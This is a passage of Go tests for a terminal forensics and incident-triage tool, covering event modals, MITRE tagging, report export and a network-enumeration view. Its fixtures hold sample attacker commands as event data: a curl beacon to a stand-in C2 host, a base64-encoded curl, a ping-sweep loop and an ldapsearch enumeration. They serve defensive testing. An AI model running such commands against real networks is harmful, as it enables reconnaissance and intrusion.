	handleKey(app, nil, KeyEvent{Kind: KeyHome}, nil)
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'o'}, nil)
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'k'}, nil)
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: ':'}, nil)
	if app.EditEventNotes != "ok:healthcheck" {
		t.Fatalf("expected cursor-edited notes 'ok:healthcheck', got %q", app.EditEventNotes)
	}

	// Also open Edit modal from inside Event Detail modal via 'e' (Esc returns to Event Detail)
	app.Modal = nil
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'o'}, nil)
	if app.Modal == nil || app.Modal.Kind != ModalEventDetail {
		t.Fatalf("expected ModalEventDetail on 'o', got %+v", app.Modal)
	}
	detOut := RenderScreen(app, 120, 28)
	if !strings.Contains(detOut, "Status: NOISE") || !strings.Contains(detOut, "N:noise  e:edit") || !strings.Contains(detOut, "y:copy") {
		t.Fatalf("expected Event Detail modal to display Status: NOISE, y:copy, and N:noise e:edit shortcuts")
	}
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'e'}, nil)
	if app.Modal == nil || app.Modal.Kind != ModalEditEvent || !app.EditEventReturnDetail {
		t.Fatalf("expected 'e' inside Event Detail modal to open ModalEditEvent (returnDetail=true), got %+v", app.Modal)
	}
	handleKey(app, nil, KeyEvent{Kind: KeyEsc}, nil)
	if app.Modal == nil || app.Modal.Kind != ModalEventDetail {
		t.Fatalf("expected Esc from EditEvent to return to ModalEventDetail, got %+v", app.Modal)
	}
}

func TestMitrePickerSearchScrollAndApplyFromEventDetail(t *testing.T) {
	cat := []MitreCatalogItem{
		{ID: "T1003.008", Name: "/etc/passwd and /etc/shadow", Tactic: "Credential Access", Category: "credential_access", URL: "https://attack.mitre.org/techniques/T1003/008/"},
		{ID: "T1082", Name: "System Information Discovery", Tactic: "Discovery", Category: "discovery", URL: "https://attack.mitre.org/techniques/T1082/"},
		{ID: "T1518.001", Name: "Security Software Discovery", Tactic: "Discovery", Category: "discovery", URL: "https://attack.mitre.org/techniques/T1518/001/"},
	}
	app := &AppState{
		DBPath:       "case.db",
		ActiveView:   ViewEvents,
		FocusPane:    PaneEventList,
		MitreCatalog: cat,
		EventDetail: &EventDetail{
			Event: EventListItem{
				ID: 12, TS: "2026-12-13 09:00:00", Host: "web01", Source: "edr",
				Text: "systemctl status falcon-sensor", Severity: "high",
				MitreOverride: "T1518.001",
				MitreAttack:   []MitreRef{{ID: "T1518.001", Name: "Security Software Discovery", Tactic: "Discovery", URL: "https://attack.mitre.org/techniques/T1518/001/"}},
			},
			Findings: []EventFindingDetail{
				{RuleID: "cred_shadow", RuleName: "Shadow File Read", Severity: "high", Overridden: true},
			},
		},
		Modal: &ModalState{Kind: ModalEventDetail, Title: "Event #12 Detail"},
	}

	// Detail modal shows [MARKER OVERRIDE] and [overridden] on original auto-finding
	detOut := RenderScreen(app, 120, 30)
	for _, needle := range []string{"[MARKER OVERRIDE]", "T1518.001 Security Software Discovery", "[overridden]", "m:marker"} {
		if !strings.Contains(detOut, needle) {
			t.Fatalf("expected Event Detail modal to contain %q", needle)
		}
	}

	// Open searchable MITRE picker via 'm' inside Event Detail
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'm'}, nil)
	if app.Modal == nil || app.Modal.Kind != ModalMitrePicker || !app.MitrePickerReturnDetail {
		t.Fatalf("expected ModalMitrePicker (returnDetail=true) on 'm', got %+v", app.Modal)
	}

	// Live search for "security software" narrows to T1518.001
	for _, r := range "security software" {
		handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: r}, nil)
	}
	filt := app.filteredMitreCatalog()
	if len(filt) != 1 || filt[0].ID != "T1518.001" {
		t.Fatalf("expected search 'security software' -> [T1518.001], got %+v", filt)
	}
	pickOut := RenderScreen(app, 120, 30)
	if !strings.Contains(pickOut, "Security Software Discovery") || !strings.Contains(pickOut, "Ctrl+X:reset auto") {
		t.Fatalf("expected MITRE picker render to show filtered technique and reset hint")
	}

	// Clear and search "enum" -> matches Discovery techniques via enumeration alias
	app.MitrePickerQuery = "enum"
	enumHits := app.filteredMitreCatalog()
	if len(enumHits) != 2 {
		t.Fatalf("expected 'enum' alias to match 2 Discovery items, got %+v", enumHits)
	}

	// Tab toggles multi-select checkmarks
	app.MitrePickerChecks = make(map[string]bool)
	app.MitrePickerIdx = 0
	handleKey(app, nil, KeyEvent{Kind: KeyTab}, nil)
	if !app.MitrePickerChecks["T1082"] {
		t.Fatalf("expected Tab to check T1082, got %+v", app.MitrePickerChecks)
	}

	// Esc returns to Event Detail modal
	handleKey(app, nil, KeyEvent{Kind: KeyEsc}, nil)
	if app.Modal == nil || app.Modal.Kind != ModalEventDetail {
		t.Fatalf("expected Esc to return to ModalEventDetail, got %+v", app.Modal)
	}
}

func TestVerifiedBadgeFilterAndIOCPickerOption(t *testing.T) {
	app := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewEvents,
		FocusPane:  PaneEventList,
		Summary:    GraphSummary{Events: 2, VerifiedCount: 1, HostsCount: 1, TotalHosts: 1},
		Events: []EventListItem{
			{ID: 1, TS: "2026-12-13 09:00:00", Host: "srv01", Text: "systemctl status falcon", Severity: "medium", Verified: true, VerifiedAt: "2027-01-02 01:00:00Z"},
			{ID: 2, TS: "2026-12-13 09:01:00", Host: "srv01", Text: "curl https://auto.invalid", Severity: "high", Verified: false},
		},
		SelectedEventIdx: 0,
	}

	out := RenderScreen(app, 120, 28)
	for _, needle := range []string{"VER:1", "[VER]"} {
		if !strings.Contains(out, needle) {
			t.Fatalf("expected Events view to contain %q", needle)
		}
	}

	// 'U' toggles verified-only filter and IOC picker inherits VerifiedOnly
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'U'}, nil)
	if !app.VerifiedOnly {
		t.Fatalf("expected U to enable VerifiedOnly")
	}
	app.StatusMsg = ""
	outU := RenderScreen(app, 120, 28)
	if !strings.Contains(outU, "VERIFIED") {
		t.Fatalf("expected Events header to show VERIFIED badge")
	}
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'i'}, nil)
	if app.Modal == nil || app.Modal.Kind != ModalIOCExtract || !app.IOCPickerVerifiedOnly {
		t.Fatalf("expected IOC picker to inherit VerifiedOnly=true")
	}
	iocOut := RenderScreen(app, 120, 28)
	if !strings.Contains(iocOut, "v:VerifiedOnly[ON]") {
		t.Fatalf("expected IOC picker to show v:VerifiedOnly[ON]")
	}
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'v'}, nil)
	if app.IOCPickerVerifiedOnly {
		t.Fatalf("expected 'v' inside IOC picker to toggle VerifiedOnly off")
	}

	// Event Detail modal displays [VERIFIED <ts>] vs [AUTOMATED]
	app.Modal = nil
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'o'}, nil)
	detVer := RenderScreen(app, 120, 28)
	if !strings.Contains(detVer, "Attribution: [VERIFIED 2027-01-02 01:00:00Z]") {
		t.Fatalf("expected Event Detail modal to display verified attribution badge")
	}
	app.EventDetail = &EventDetail{Event: app.Events[1]}
	detAuto := RenderScreen(app, 120, 28)
	if !strings.Contains(detAuto, "Attribution: [AUTOMATED]") {
		t.Fatalf("expected Event Detail modal to display automated attribution badge")
	}
}

func TestParseKeysDeleteAndCtrlCursorKeys(t *testing.T) {
	burst := []byte("\x1b[3~\x01\x05\x0b\x15")
	evs, consumed := parseKeys(burst)
	if consumed != len(burst) {
		t.Fatalf("expected %d bytes consumed, got %d", len(burst), consumed)
	}
	want := []KeyEvent{
		{Kind: KeyDelete},
		{Kind: KeyCtrlA},
		{Kind: KeyCtrlE},
		{Kind: KeyCtrlK},
		{Kind: KeyCtrlU},
	}
	if len(evs) != len(want) {
		t.Fatalf("expected %d events, got %d: %+v", len(want), len(evs), evs)
	}
	for i := range want {
		if evs[i] != want[i] {
			t.Fatalf("event %d mismatch: got %+v, want %+v", i, evs[i], want[i])
		}
	}
}

func TestExtractModalFormatCyclingCursorEditingAndToggles(t *testing.T) {
	app := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewEvents,
		FocusPane:  PaneEventList,
		Events: []EventListItem{
			{ID: 42, TS: "2026-12-14 08:00:00", Host: "web01", Text: "curl http://evil"},
		},
		ShowDecoded:  true,
		VerifiedOnly: true,
	}
	app.openExtractModal()
	if app.ExtractScopeIdx != 0 || app.ExtractFormatIdx != 0 || app.ExtractPath != "trace_event_42.pdf" {
		t.Fatalf("unexpected initial extract state: scope=%d fmt=%d path=%q", app.ExtractScopeIdx, app.ExtractFormatIdx, app.ExtractPath)
	}
	if !app.ExtractIncludeCards || !app.ExtractIncludeTable || !app.ExtractIncludeDecoded || !app.ExtractIncludeMitre || !app.ExtractIncludeNotes || !app.ExtractVerifiedOnly {
		t.Fatalf("expected all content toggles true (inheriting ShowDecoded & VerifiedOnly)")
	}

	// Render fits cleanly on 80x24 and shows format chips + toggles
	small := RenderScreen(app, 80, 24)
	for _, needle := range []string{"Extract Findings & Report", "PDF", "Typst", "Markdown", "CSV", "JSON", "Copyable Evidence Table", "Verified Events Only"} {
		if !strings.Contains(small, needle) {
			t.Fatalf("expected extract modal to contain %q", needle)
		}
	}

	// Cycle Format: PDF -> Typst -> Markdown -> CSV -> JSON
	handleKey(app, nil, KeyEvent{Kind: KeyRight}, nil)
	if app.ExtractPath != "trace_event_42.typ" {
		t.Fatalf("expected .typ after Right, got %q", app.ExtractPath)
	}
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: ' '}, nil)
	if app.ExtractPath != "trace_event_42.md" {
		t.Fatalf("expected .md after Space, got %q", app.ExtractPath)
	}
	handleKey(app, nil, KeyEvent{Kind: KeyRight}, nil)
	if app.ExtractPath != "trace_event_42.csv" {
		t.Fatalf("expected .csv, got %q", app.ExtractPath)
	}
	// CSV mode notes doc-only toggles
	csvOut := RenderScreen(app, 100, 28)
	if !strings.Contains(csvOut, "(PDF/Typst/MD)") {
		t.Fatalf("expected doc-only hint for cards/table when CSV format selected")
	}

	// Move to Path (row 2) and test real mid-string cursor editing
	handleKey(app, nil, KeyEvent{Kind: KeyDown}, nil)
	if app.ExtractRowIdx != 2 {
		t.Fatalf("expected row 2 (Path), got %d", app.ExtractRowIdx)
	}
	handleKey(app, nil, KeyEvent{Kind: KeyHome}, nil)
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'a'}, nil)
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: '_'}, nil)
	if app.ExtractPath != "a_trace_event_42.csv" || !app.ExtractPathCustom {
		t.Fatalf("expected prefix insert at Home, got path=%q custom=%v", app.ExtractPath, app.ExtractPathCustom)
	}
	handleKey(app, nil, KeyEvent{Kind: KeyDelete}, nil) // deletes 't'
	if app.ExtractPath != "a_race_event_42.csv" {
		t.Fatalf("expected Delete at cursor to remove 't', got %q", app.ExtractPath)
	}
	handleKey(app, nil, KeyEvent{Kind: KeyEnd}, nil)
	handleKey(app, nil, KeyEvent{Kind: KeyLeft}, nil)
	handleKey(app, nil, KeyEvent{Kind: KeyBackspace}, nil) // deletes 's' from .csv
	if app.ExtractPath != "a_race_event_42.cv" {
		t.Fatalf("expected Backspace before last char, got %q", app.ExtractPath)
	}

	// Fix back to .csv and verify switching Format preserves custom stem
	app.ExtractPath = "custom_case.csv"
	app.ExtractPathCursor = len([]rune(app.ExtractPath))
	app.ExtractPathCustom = true
	handleKey(app, nil, KeyEvent{Kind: KeyUp}, nil)    // Format row
	handleKey(app, nil, KeyEvent{Kind: KeyRight}, nil) // JSON
	if app.ExtractPath != "custom_case.json" {
		t.Fatalf("expected custom stem preserved across format change, got %q", app.ExtractPath)
	}
	// Switching Scope does NOT overwrite custom path
	handleKey(app, nil, KeyEvent{Kind: KeyUp}, nil)    // Scope row
	handleKey(app, nil, KeyEvent{Kind: KeyRight}, nil) // Pinned
	if app.ExtractPath != "custom_case.json" {
		t.Fatalf("expected custom path preserved on scope change, got %q", app.ExtractPath)
	}

	// Toggle all 6 content checkboxes (rows 4..9)
	app.ExtractRowIdx = 4
	for i := 0; i < 6; i++ {
		handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: ' '}, nil)
		handleKey(app, nil, KeyEvent{Kind: KeyDown}, nil)
	}
	if app.ExtractIncludeCards || app.ExtractIncludeTable || app.ExtractIncludeDecoded || app.ExtractIncludeMitre || app.ExtractIncludeNotes || app.ExtractVerifiedOnly {
		t.Fatalf("expected all 6 checkboxes toggled off")
	}
}

func TestFormFieldCursorEditing(t *testing.T) {
	app := &AppState{
		Modal: &ModalState{
			Kind:      ModalFilter,
			Title:     "Filter",
			Fields:    []FormField{{Label: "Query", Value: "ac"}},
			ActiveIdx: 0,
		},
	}
	handleKey(app, nil, KeyEvent{Kind: KeyLeft}, nil)
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'b'}, nil)
	if app.Modal.Fields[0].Value != "abc" || app.Modal.Fields[0].Cursor != 2 {
		t.Fatalf("expected mid-string insert -> 'abc' cursor=2, got %q cursor=%d", app.Modal.Fields[0].Value, app.Modal.Fields[0].Cursor)
	}
	handleKey(app, nil, KeyEvent{Kind: KeyCtrlK}, nil)
	if app.Modal.Fields[0].Value != "ab" {
		t.Fatalf("expected Ctrl+K to truncate to 'ab', got %q", app.Modal.Fields[0].Value)
	}
	handleKey(app, nil, KeyEvent{Kind: KeyHome}, nil)
	handleKey(app, nil, KeyEvent{Kind: KeyDelete}, nil)
	if app.Modal.Fields[0].Value != "b" {
		t.Fatalf("expected Home+Delete to yield 'b', got %q", app.Modal.Fields[0].Value)
	}
}

func TestCSVColumnsPickerSelectReorderAndPersist(t *testing.T) {
	app := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewEvents,
		FocusPane:  PaneEventList,
		Events: []EventListItem{
			{ID: 9, TS: "2026-12-14 08:00:00", Host: "web01", Text: "curl http://evil"},
		},
	}

	// Open Extract modal and switch to CSV -> row 10 ("Columns") appears
	app.openExtractModal()
	handleKey(app, nil, KeyEvent{Kind: KeyRight}, nil) // typst
	handleKey(app, nil, KeyEvent{Kind: KeyRight}, nil) // md
	handleKey(app, nil, KeyEvent{Kind: KeyRight}, nil) // csv
	if extractFormatOptions[app.ExtractFormatIdx].key != "csv" {
		t.Fatalf("expected csv format, got %q", extractFormatOptions[app.ExtractFormatIdx].key)
	}
	extOut := RenderScreen(app, 80, 24)
	if !strings.Contains(extOut, "Columns") || !strings.Contains(extOut, "default cols") {
		t.Fatalf("expected CSV Columns row in Extract modal, got: %s", extOut)
	}

	// Navigate up from Format (1) -> Scope (0) -> wrap to Columns (10), press Enter
	handleKey(app, nil, KeyEvent{Kind: KeyUp}, nil)
	handleKey(app, nil, KeyEvent{Kind: KeyUp}, nil)
	if app.ExtractRowIdx != 10 {
		t.Fatalf("expected wrap to row 10 (Columns), got %d", app.ExtractRowIdx)
	}
	handleKey(app, nil, KeyEvent{Kind: KeyEnter}, nil)
	if app.Modal == nil || app.Modal.Kind != ModalCSVColumns || app.CSVColPickerSchema != "extract" {
		t.Fatalf("expected ModalCSVColumns(extract), got %+v", app.Modal)
	}

	// Uncheck all, select host & ts, reorder ts before host using 'K', save with Enter
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'n'}, nil)
	handleKey(app, nil, KeyEvent{Kind: KeyDown}, nil) // 1: relation
	handleKey(app, nil, KeyEvent{Kind: KeyDown}, nil) // 2: ts
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: ' '}, nil)
	handleKey(app, nil, KeyEvent{Kind: KeyDown}, nil) // 3: host
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: ' '}, nil)
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'K'}, nil) // move host above ts
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: ']'}, nil) // move host back below ts
	pickOut := RenderScreen(app, 80, 24)
	if !strings.Contains(pickOut, "CSV Columns — Select & Order") || !strings.Contains(pickOut, "Included: 2/") {
		t.Fatalf("unexpected CSV Columns modal render: %s", pickOut)
	}
	handleKey(app, nil, KeyEvent{Kind: KeyEnter}, nil)
	if app.Modal == nil || app.Modal.Kind != ModalExtract {
		t.Fatalf("expected return to ModalExtract after saving CSV columns, got %+v", app.Modal)
	}
	cols, isCustom := app.selectedCSVColumns("extract")
	if !isCustom || len(cols) != 2 || cols[0] != "ts" || cols[1] != "host" {
		t.Fatalf("expected custom cols [ts host], got %v (custom=%v)", cols, isCustom)
	}

	// Open IOC picker, press 'c' to open CSV column picker, press Esc to cancel without modifying
	app.Modal = nil
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'i'}, nil)
	iocOut := RenderScreen(app, 80, 24)
	if !strings.Contains(iocOut, "All 22 default cols") {
		t.Fatalf("expected IOC picker to show 'All 22 default cols', got: %s", iocOut)
	}
	for _, tc := range []struct {
		schema string
		want   string
	}{
		{"extract", "user"},
		{"case", "user"},
		{"ioc", "user"},
		{"ioc_unique", "users"},
	} {
		found := false
		for _, c := range defaultCSVColumnsForSchema(tc.schema) {
			if c == tc.want {
				found = true
				break
			}
		}
		if !found {
			t.Fatalf("expected schema %q to include %q", tc.schema, tc.want)
		}
	}
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'c'}, nil)
	if app.Modal == nil || app.Modal.Kind != ModalCSVColumns || app.CSVColPickerSchema != "ioc" {
		t.Fatalf("expected ModalCSVColumns(ioc), got %+v", app.Modal)
	}
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'n'}, nil)
	handleKey(app, nil, KeyEvent{Kind: KeyEsc}, nil) // discard draft
	if app.Modal == nil || app.Modal.Kind != ModalIOCExtract {
		t.Fatalf("expected Esc to return to ModalIOCExtract")
	}
	_, iocCustom := app.selectedCSVColumns("ioc")
	if iocCustom {
		t.Fatalf("expected discarded IOC column draft not to persist")
	}
}

func TestEditableTextWideCJKWidthAndIOC80ColFit(t *testing.T) {
	cjk := "中文测试报告_report_name.pdf"
	maxW := 20
	for _, cur := range []int{0, 2, 5, 10, len([]rune(cjk))} {
		got := renderEditableText(cjk, cur, maxW, true)
		if w := visibleRuneLen(got); w != maxW {
			t.Fatalf("renderEditableText(cur=%d) width mismatch: got %d, want %d (%q)", cur, w, maxW, got)
		}
	}

	app := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewEvents,
		FocusPane:  PaneEventList,
	}
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'i'}, nil)
	out80 := RenderScreen(app, 80, 24)
	if !strings.Contains(out80, "b:DecodeB64[") {
		t.Fatalf("expected IOC picker opts line to fit at 80 cols with b:DecodeB64[, got: %s", out80)
	}
}

func TestEventDetailClipboardCopyPickerAndInstantYank(t *testing.T) {
	var captured []string
	origFn := clipboardCopyFn
	clipboardCopyFn = func(text string) (string, error) {
		captured = append(captured, text)
		return "mock", nil
	}
	defer func() { clipboardCopyFn = origFn }()

	// Verify OSC52 formatting (standard + tmux passthrough)
	if seq := formatOSC52("abc", false); seq != "\x1b]52;c;YWJj\x07" {
		t.Fatalf("unexpected OSC52 sequence: %q", seq)
	}
	if seq := formatOSC52("abc", true); seq != "\x1bPtmux;\x1b\x1b]52;c;YWJj\x07\x1b\\" {
		t.Fatalf("unexpected tmux OSC52 sequence: %q", seq)
	}

	app := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewEvents,
		FocusPane:  PaneEventList,
		EventDetail: &EventDetail{
			Event: EventListItem{
				ID: 99, TS: "2026-12-15 12:00:00", Host: "srv01", User: "alice", Source: "edr",
				File: "edr.log", LineNo: 4, TriageStatus: "active",
				Text:        "echo Y3VybCBodHRwOi8vZXZpbA== | base64 -d",
				DecodedText: "curl http://evil",
				Notes:       "suspicious decode",
				MitreAttack: []MitreRef{{ID: "T1140", Name: "Deobfuscate", Tactic: "Defense Evasion", URL: "https://attack.mitre.org/techniques/T1140/"}},
			},
		},
		Modal: &ModalState{Kind: ModalEventDetail, Title: "Event #99 Detail"},
	}

	// Instant yank ('Y') copies raw event text directly and detail modal shows User
	detOut := RenderScreen(app, 90, 24)
	if !strings.Contains(detOut, "User: alice") {
		t.Fatalf("expected Event Detail modal to render 'User: alice', got: %s", detOut)
	}
	if sum := formatEventDetailClipboardSummary(app.EventDetail); !strings.Contains(sum, "User: alice") {
		t.Fatalf("expected clipboard summary to include 'User: alice', got: %s", sum)
	}
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'Y'}, nil)
	if len(captured) != 1 || captured[0] != app.EventDetail.Event.Text {
		t.Fatalf("expected instant yank to copy event text, got %q", captured)
	}
	if !strings.Contains(app.StatusMsg, "Copied Event Text") {
		t.Fatalf("expected clipboard status confirmation, got %q", app.StatusMsg)
	}

	// Copy picker ('y') lists all 5 items and renders cleanly on 80x24
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'y'}, nil)
	if app.Modal == nil || app.Modal.Kind != ModalCopyPicker || len(app.CopyPickerItems) != 5 {
		t.Fatalf("expected ModalCopyPicker with 5 items, got modal=%+v count=%d", app.Modal, len(app.CopyPickerItems))
	}
	pickOut := RenderScreen(app, 80, 24)
	for _, needle := range []string{"Copy Event Content to Clipboard", "Event Text", "Decoded Base64 Payload", "MITRE ATT&CK References", "Analyst Notes", "Full Event Summary"} {
		if !strings.Contains(pickOut, needle) {
			t.Fatalf("expected Copy Picker modal to contain %q", needle)
		}
	}

	// Press '2' to copy Decoded Base64 Payload immediately and return to Event Detail
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: '2'}, nil)
	if app.Modal == nil || app.Modal.Kind != ModalEventDetail {
		t.Fatalf("expected return to ModalEventDetail after copy, got %+v", app.Modal)
	}
	if len(captured) != 2 || captured[1] != "curl http://evil" {
		t.Fatalf("expected '2' to copy decoded base64, got %q", captured)
	}

	// Reopen picker, navigate to item 5 (Full Event Summary), press Enter
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'y'}, nil)
	for i := 0; i < 4; i++ {
		handleKey(app, nil, KeyEvent{Kind: KeyDown}, nil)
	}
	handleKey(app, nil, KeyEvent{Kind: KeyEnter}, nil)
	if len(captured) != 3 || !strings.Contains(captured[2], "Event #99") || !strings.Contains(captured[2], "Decoded Base64:") || !strings.Contains(captured[2], "suspicious decode") {
		t.Fatalf("expected Full Event Summary copied, got %q", captured)
	}
}

func TestNetEnumViewCategoriesLoopsAndTargetsRollup(t *testing.T) {
	app := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewEvents,
		FocusPane:  PaneEventList,
		NetEnum: NetEnumBreakdown{
			Summary: NetEnumSummary{
				TotalItems:       3,
				TotalLoops:       1,
				TotalConnections: 1,
				TotalEnum:        1,
				UniqueTargets:    2,
				InternalTargets:  1,
				InternetTargets:  1,
			},
			Categories: []NetEnumCategory{
				{Key: "loop", Label: "Programmatic Loops", Count: 1, LoopCount: 1, MaxSeverity: "high"},
				{Key: "connection", Label: "Remote Connections", Count: 1, LoopCount: 0, MaxSeverity: "medium"},
				{Key: "ad_domain_enum", Label: "AD / Domain Enum", Count: 1, LoopCount: 0, MaxSeverity: "high"},
			},
			Targets: []NetEnumTarget{
				{Target: "10.0.1.1-254", IPScope: "internal", Protocols: []string{"ping"}, Ports: []string{}, SourceHosts: []string{"web01"}, HitCount: 1, ViaLoop: true, MaxSeverity: "high", EventIDs: []int{1}},
				{Target: "c2.invalid", IPScope: "internet", Protocols: []string{"http"}, Ports: []string{"443"}, SourceHosts: []string{"web01"}, HitCount: 1, ViaLoop: false, MaxSeverity: "medium", EventIDs: []int{2}},
			},
			Items: []NetEnumItem{
				{EventID: 1, TS: "2026-12-16 09:00:00", SourceHost: "web01", Kind: "loop", Category: "loop", Protocol: "ping", IsLoop: true, LoopKind: "BASH FOR", TargetSummary: "10.0.1.1-254", IPScope: "internal", EstimatedTargets: 254, Severity: "high", FromDecoded: true, Snippet: "for i in $(seq 1 254); do ping 10.0.1.$i; done", LoopDetail: "BASH FOR over 10.0.1.1-254 (~254 target(s))"},
				{EventID: 2, TS: "2026-12-16 09:01:00", SourceHost: "web01", Kind: "connection", Category: "connection", Protocol: "http", IsLoop: false, TargetSummary: "c2.invalid", Ports: "443", IPScope: "internet", EstimatedTargets: 1, Severity: "medium", Snippet: "curl https://c2.invalid/beacon"},
				{EventID: 3, TS: "2026-12-16 09:02:00", SourceHost: "web01", Kind: "enum", Category: "ad_domain_enum", Protocol: "enum", IsLoop: false, Severity: "high", Snippet: "ldapsearch -x -H ldap://dc01.corp.local"},
			},
		},
	}

	// Switch to [4] Conn & Enum via '4'
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: '4'}, nil)
	if app.ActiveView != ViewNetEnum || app.FocusPane != PaneNetCats {
		t.Fatalf("expected ViewNetEnum / PaneNetCats on '4', got view=%v pane=%v", app.ActiveView, app.FocusPane)
	}
	outWide := RenderScreen(app, 128, 30)
	for _, needle := range []string{"[4] Conn & Enum", "Programmatic Loops", "10.0.1.1-254", "BASH FOR", "[B64]", "c2.invalid", "ldapsearch"} {
		if !strings.Contains(outWide, needle) {
			t.Fatalf("expected wide NetEnum view to contain %q", needle)
		}
	}
	// Verify 80x24 and 110x32 header compatibility
	out110 := RenderScreen(app, 110, 32)
	if !strings.Contains(out110, "[1] Events & Trace") || !strings.Contains(out110, "[4] Net") {
		t.Fatalf("expected 110-col header to retain [1] Events & Trace and [4] Net")
	}
	out80 := RenderScreen(app, 80, 24)
	if !strings.Contains(out80, "[4]Net") || !strings.Contains(out80, "Conn & Enum") {
		t.Fatalf("expected 80-col NetEnum view to render cleanly")
	}

	// Toggle loops-only ('L')
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'L'}, nil)
	if !app.NetLoopsOnly || len(app.filteredNetEnumItems()) != 1 || app.filteredNetEnumItems()[0].EventID != 1 {
		t.Fatalf("expected L to filter to only the 1 loop item, got %+v", app.filteredNetEnumItems())
	}

	// Toggle Unique Targets Rollup ('t')
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 't'}, nil)
	if !app.NetTargetMode {
		t.Fatalf("expected 't' to enable NetTargetMode")
	}
	tgtOut := RenderScreen(app, 120, 28)
	for _, needle := range []string{"Target Rollup (2)", "10.0.1.1-254", "INT", "EXT", "VIA LOOP", "c2.invalid"} {
		if !strings.Contains(tgtOut, needle) {
			t.Fatalf("expected Target Rollup view to contain %q", needle)
		}
	}

	// Pressing Enter on target jumps to Events filtered by subnet prefix "10.0.1."
	handleKey(app, nil, KeyEvent{Kind: KeyEnter}, nil)
	if app.ActiveView != ViewEvents || app.EventQuery != "10.0.1." {
		t.Fatalf("expected Enter on IP-range target to filter Events by '10.0.1.', got view=%v query=%q", app.ActiveView, app.EventQuery)
	}
}

func TestMultiSelectVisualRangeHighlightAndBulkModals(t *testing.T) {
	app := &AppState{
		DBPath:     "case.db",
		ActiveView: ViewEvents,
		FocusPane:  PaneEventList,
		Events: []EventListItem{
			{ID: 10, TS: "2026-12-16 10:00:00", Host: "web01", Text: "curl https://one.invalid", Severity: "high"},
			{ID: 11, TS: "2026-12-16 10:01:00", Host: "web01", Text: "curl https://two.invalid", Severity: "high"},
			{ID: 12, TS: "2026-12-16 10:02:00", Host: "web01", Text: "curl https://three.invalid", Severity: "low"},
		},
		SelectedEventIdx: 0,
	}

	// Start Visual Range Select with 's', extend down 1 row -> highlights IDs 10 & 11
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 's'}, nil)
	handleKey(app, nil, KeyEvent{Kind: KeyDown}, nil)
	if !app.VisualSelectActive {
		t.Fatalf("expected VisualSelectActive=true")
	}
	visOut := RenderScreen(app, 110, 28)
	if !strings.Contains(visOut, "VISUAL:2") || !strings.Contains(visOut, "▌") {
		t.Fatalf("expected VISUAL:2 badge and range highlight gutter in Events view")
	}
	ids := app.selectedEventIDsForAction()
	if len(ids) != 2 || ids[0] != 10 || ids[1] != 11 {
		t.Fatalf("expected selected IDs [10 11], got %v", ids)
	}

	// Open Bulk Delete confirm modal with 'd'
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'd'}, nil)
	if app.Modal == nil || app.Modal.Kind != ModalConfirmDelete || app.Modal.DeleteKind != "events" || len(app.Modal.DeleteEventIDs) != 2 {
		t.Fatalf("expected bulk ModalConfirmDelete(events, 2), got %+v", app.Modal)
	}
	handleKey(app, nil, KeyEvent{Kind: KeyEsc}, nil) // cancel delete

	// Commit visual range to pins with Space, then press 'e' -> Bulk Edit modal
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: ' '}, nil)
	if app.VisualSelectActive || !app.PinnedEvents[10] || !app.PinnedEvents[11] || app.PinnedEvents[12] {
		t.Fatalf("expected Space to commit [10, 11] to PinnedEvents, got %+v", app.PinnedEvents)
	}
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'e'}, nil)
	if app.Modal == nil || app.Modal.Kind != ModalEditEvent || len(app.EditEventIDs) != 2 {
		t.Fatalf("expected bulk ModalEditEvent for 2 IDs, got %+v", app.Modal)
	}
	bulkOut := RenderScreen(app, 80, 24)
	for _, needle := range []string{"Bulk Edit 2 Event(s)", "Keep", "Verified", "Automated", "Keep existing", "blank = keep"} {
		if !strings.Contains(bulkOut, needle) {
			t.Fatalf("expected bulk Edit Event modal to contain %q, got: %s", needle, bulkOut)
		}
	}
	handleKey(app, nil, KeyEvent{Kind: KeyEsc}, nil)

	// Open Bulk MITRE Picker with 'm'
	app.MitreCatalog = []MitreCatalogItem{
		{ID: "T1518.001", Name: "Security Software Discovery", Tactic: "Discovery", Category: "discovery"},
	}
	handleKey(app, nil, KeyEvent{Kind: KeyRune, Rune: 'm'}, nil)
